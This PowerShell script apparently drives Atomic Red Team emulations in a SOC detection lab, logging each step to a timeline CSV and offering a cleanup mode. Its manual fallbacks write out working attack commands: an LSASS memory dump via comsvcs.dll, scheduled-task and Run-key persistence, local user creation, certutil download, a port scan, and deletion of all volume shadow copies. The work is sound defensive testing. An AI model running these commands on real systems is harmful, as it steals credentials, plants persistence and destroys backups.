<#
.SYNOPSIS
  Runs the Atomic Red Team tests that exercise this lab's Windows detections, and logs a timeline.

.DESCRIPTION
  Run on the Windows endpoint ONLY (never on your own PC), in an elevated PowerShell:
      powershell -ExecutionPolicy Bypass -File C:\soc-lab\run-windows-atomics.ps1
  Each test is run through Invoke-AtomicTest by name. If that test name is missing from the installed
  atomics (names change between releases), an equivalent manual emulation runs instead and the log says so.
  Every step is written to C:\soc-lab\attack-timeline.csv for the incident report.

.PARAMETER Cleanup
  Undo every test (removes the users, tasks, run keys and files the tests created).

.PARAMETER LinuxTarget
  IP to port-scan for T1046 (the Ubuntu endpoint, where Suricata listens).
#>
param(
    [switch]$Cleanup,
    [string]$LinuxTarget = '10.10.1.20'
)

$ErrorActionPreference = 'Continue'
Import-Module 'C:\AtomicRedTeam\invoke-atomicredteam\Invoke-AtomicRedTeam.psd1' -Force
$Atomics  = 'C:\AtomicRedTeam\atomics'
$Timeline = 'C:\soc-lab\attack-timeline.csv'
if (-not (Test-Path $Timeline)) { 'timestamp_utc,technique,test,method,action' | Out-File $Timeline -Encoding utf8 }

function Write-Step($technique, $test, $method, $action) {
    $ts = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
    "$ts,$technique,`"$test`",$method,$action" | Add-Content $Timeline
    Write-Host "[$ts] $technique  $test  ($method, $action)"
}

function Test-AtomicExists($technique, $name) {
    $yaml = Join-Path $Atomics "$technique\$technique.yaml"
    if (-not (Test-Path $yaml)) { return $false }
    $names = (Get-AtomicTechnique -Path $yaml).atomic_tests | ForEach-Object { $_.name }
    return $names -contains $name
}

$TempUser = 'soclab-atk'
$Tests = @(
    @{ T='T1003.001'; Name='Dump LSASS.exe Memory using comsvcs.dll'
       Manual={ $p=(Get-Process lsass).Id; & rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p C:\AtomicRedTeam\lsass.dmp full }
       Undo  ={ Remove-Item C:\AtomicRedTeam\lsass.dmp -ErrorAction SilentlyContinue } },

    @{ T='T1059.001'; Name='__manual__'
       Manual={ $b=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output soc-lab-encoded-test')); powershell.exe -NoProfile -EncodedCommand $b }
       Undo  ={ } },

    @{ T='T1053.005'; Name='Scheduled Task Startup Script'
       Manual={ schtasks.exe /create /tn 'SocLabTask' /tr 'cmd.exe /c echo soc-lab' /sc onlogon /ru System /f }
       Undo  ={ schtasks.exe /delete /tn 'SocLabTask' /f 2>$null } },

    @{ T='T1547.001'; Name='Reg Key Run'
       Manual={ reg.exe add 'HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' /v SocLab /t REG_SZ /d 'C:\Windows\System32\calc.exe' /f }
       Undo  ={ reg.exe delete 'HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' /v SocLab /f 2>$null } },

    @{ T='T1087.001'; Name='__manual__'
       Manual={ whoami /all; net user; net localgroup administrators; systeminfo; ipconfig /all; tasklist; hostname }
       Undo  ={ } },

    @{ T='T1105'; Name='certutil download (urlcache)'
       Manual={ certutil.exe -urlcache -split -f 'https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/LICENSE.txt' C:\AtomicRedTeam\certutil-test.txt }
       Undo  ={ Remove-Item C:\AtomicRedTeam\certutil-test.txt -ErrorAction SilentlyContinue } },

    @{ T='T1136.001'; Name='Create a new user in a command prompt'
       Manual={ net.exe user $TempUser 'S0cLab!Temp#2026' /add }
       Undo  ={ net.exe user $TempUser /delete 2>$null } },

    @{ T='T1046'; Name='__manual__'
       Manual={ foreach ($port in 20..120 + 443,445,3306,3389,5432,8080) { $c=New-Object Net.Sockets.TcpClient; $null=$c.BeginConnect($LinuxTarget,$port,$null,$null).AsyncWaitHandle.WaitOne(150); $c.Close() } }
       Undo  ={ } },

    # Last on purpose: it deletes shadow copies on this lab VM.
    @{ T='T1490'; Name='Windows - Delete Volume Shadow Copies'
       Manual={ vssadmin.exe delete shadows /all /quiet }
       Undo  ={ } }
)

foreach ($t in $Tests) {
    $useAtomic = ($t.Name -ne '__manual__') -and (Test-AtomicExists $t.T $t.Name)
    if ($Cleanup) {
        if ($useAtomic) { Invoke-AtomicTest $t.T -TestNames $t.Name -Cleanup | Out-Null }
        & $t.Undo
        Write-Step $t.T $t.Name ($(if ($useAtomic) {'atomic'} else {'manual'})) 'cleanup'
        continue
    }
    if ($useAtomic) {
        Invoke-AtomicTest $t.T -TestNames $t.Name -GetPrereqs | Out-Null
        Write-Step $t.T $t.Name 'atomic' 'execute'
        Invoke-AtomicTest $t.T -TestNames $t.Name
    } else {
        Write-Step $t.T $t.Name 'manual' 'execute'
        & $t.Manual
    }
    Start-Sleep -Seconds 20   # space the events out so the timeline reads cleanly
}

Write-Host "`nDone. Timeline: $Timeline"
